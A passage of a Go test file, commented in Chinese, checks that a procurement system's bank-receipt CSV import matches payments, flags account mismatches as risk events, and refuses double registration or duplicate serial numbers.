		"Q002,2026-11-17,乙供应商,6222111199990000,2500.00,"+refB+",成功,",
		"合计,2,4000.00")
	imp, err := k.s.Import(ctx, 61, KindReceipt, "采购回单.csv", file)
	if err != nil {
		t.Fatal(err)
	}
	if imp.Counts["matched"] != 0 || imp.Counts["done"] != 1 || imp.Counts["account_mismatch"] != 1 {
		t.Fatalf("counts %+v rows %+v", imp.Counts, imp.Rows)
	}
	if k.int64(`SELECT count(*) FROM bank_import_rows WHERE serial = 'Q002' AND ref_type = 'po_payment' AND blocks_manual`) != 1 {
		t.Fatal("B mismatch row must block manual registration")
	}
	if k.int64(`SELECT count(*) FROM risk_events WHERE rule_code = 'bank_account_mismatch' AND subject_id = $1`, sB) != 1 {
		t.Fatal("mismatch risk alert")
	}
	iid, _ := ids.Parse(ids.BankImport, imp.ID)
	// 系统已经提交过，财务再点「提交」必须被拦下（没有任何「配上待提交」的行）——同一笔付款不能登记两次
	if res, err := k.s.Submit(ctx, 62, enum.RoleFinance, iid, nil); err == nil || res != nil || !strings.Contains(err.Error(), "没有") {
		t.Fatalf("double submit must be refused: %+v %v", res, err)
	}
	// A：系统已走采购付款登记——批次已完成、记流水号与回单编号（登记人记导入的人）、采购单预付到账进上线验真、台账记一笔预付
	if k.int64(`SELECT count(*) FROM po_payments WHERE id = $1 AND status = $2 AND bank_ref = 'Q001' AND paid_on = '2026-11-17' AND registered_by = 61
		AND voucher_key LIKE 'bank_import:%'`, payA, enum.POPayDone) != 1 {
		t.Fatal("A not registered")
	}
	if k.int64(`SELECT count(*) FROM purchase_orders p JOIN po_payments x ON x.po_id = p.id WHERE x.id = $1 AND p.status = $2 AND p.prepay_paid = 1500000000
		AND p.prepay_balance = 1500000000`, payA, enum.POGoingLive) != 1 {
		t.Fatal("A purchase order not moved to going_live with prepay")
	}
	if k.int64(`SELECT count(*) FROM po_ledger l JOIN po_payments x ON x.po_id = l.po_id WHERE x.id = $1 AND l.kind = $2 AND l.amount = 1500000000`,
		payA, enum.POLedPrepay) != 1 {
		t.Fatal("A ledger")
	}
	if k.int64(`SELECT count(*) FROM audit_logs WHERE action = 'po_payment.register' AND object_id = $1`, ids.Format(ids.POPayment, payA)) != 1 ||
		k.int64(`SELECT count(*) FROM audit_logs WHERE object_id = $1 AND auto_rule = 'po_payment.bank_match' AND auto_basis->>'serial' = 'Q001'`, ids.Format(ids.POPayment, payA)) != 1 {
		t.Fatal("A register audit")
	}
	// B：留在待付款，原页面登记也被拦下
	if k.int64(`SELECT count(*) FROM po_payments WHERE id = $1 AND status = $2 AND bank_ref IS NULL`, payB, enum.POPayDue) != 1 {
		t.Fatal("B must stay due")
	}
	if _, err := k.s.Proc.RegisterFromBank(ctx, procurement.BankRegister{StaffID: 62, StaffRole: enum.RoleFinance, PaymentID: payB, BankRef: "Q002",
		PaidOn: "2026-11-17", Voucher: "manual"}); err == nil || !strings.Contains(err.Error(), "不符") {
		t.Fatalf("B manual register must be blocked by account mismatch: %v", err)
	}
	// 同一流水号再导：标重复
	imp2, err := k.s.Import(ctx, 61, KindReceipt, "采购回单2.csv", receiptCSV("Q001,2026-11-17,甲供应商,6222000077778888,1500.00,"+refA+",成功,"))
	if err != nil || imp2.Counts["duplicate"] != 1 {
		t.Fatalf("dup serial %+v %v", imp2.Counts, err)
	}
}

// 防重复付款：同一份回单里两行都按「单号 + 金额 + 账号」配上同一笔采购付款时，系统只登记一笔；
// 第二行留在「配上待提交」并写明原因（批次已不在待付款），再点一次提交也登记不了——钱只记一次。
func TestReceiptImportNoDoubleRegister(t *testing.T) {
	k := newKit(t)
	ctx := k.ctx
	sA, pA := k.seller("甲供应商", "6222000077778888")
	payA, refA := k.prepayDue(sA, pA, 1_500_000_000)
	file := receiptCSV(
		"Q101,2026-11-17,甲供应商,6222000077778888,1500.00,"+refA+",成功,",
		"Q102,2026-11-17,甲供应商,6222000077778888,1500.00,"+refA+",成功,",
		"合计,2,3000.00")
	imp, err := k.s.Import(ctx, 61, KindReceipt, "重复回单.csv", file)
	if err != nil {
		t.Fatal(err)
	}
	if imp.Counts["done"] != 1 || imp.Counts["matched"] != 1 {
		t.Fatalf("counts %+v rows %+v", imp.Counts, imp.Rows)
	}
	if k.int64(`SELECT count(*) FROM po_ledger WHERE po_id = (SELECT po_id FROM po_payments WHERE id = $1) AND kind = $2`, payA, enum.POLedPrepay) != 1 {
		t.Fatal("prepay booked more than once")
	}
	if k.int64(`SELECT count(*) FROM po_payments WHERE id = $1 AND status = $2 AND bank_ref = 'Q101'`, payA, enum.POPayDone) != 1 {
		t.Fatal("A not registered")
	}
	// 第二行：留在待提交，写明批次已不在待付款；人工再提交也不会多记一笔
	if k.int64(`SELECT count(*) FROM bank_import_rows WHERE serial = 'Q102' AND state = 1 AND error LIKE '%待付款%'`) != 1 {
		t.Fatal("second row must stay pending with the reason")
	}
	iid, _ := ids.Parse(ids.BankImport, imp.ID)
	res, err := k.s.Submit(ctx, 62, enum.RoleFinance, iid, nil)
	if err != nil || res.Done != 0 || res.Failed != 1 {
		t.Fatalf("manual resubmit %+v %v", res, err)
	}
	if k.int64(`SELECT count(*) FROM po_ledger WHERE po_id = (SELECT po_id FROM po_payments WHERE id = $1) AND kind = $2`, payA, enum.POLedPrepay) != 1 {
		t.Fatal("prepay booked twice after manual resubmit")
	}
}
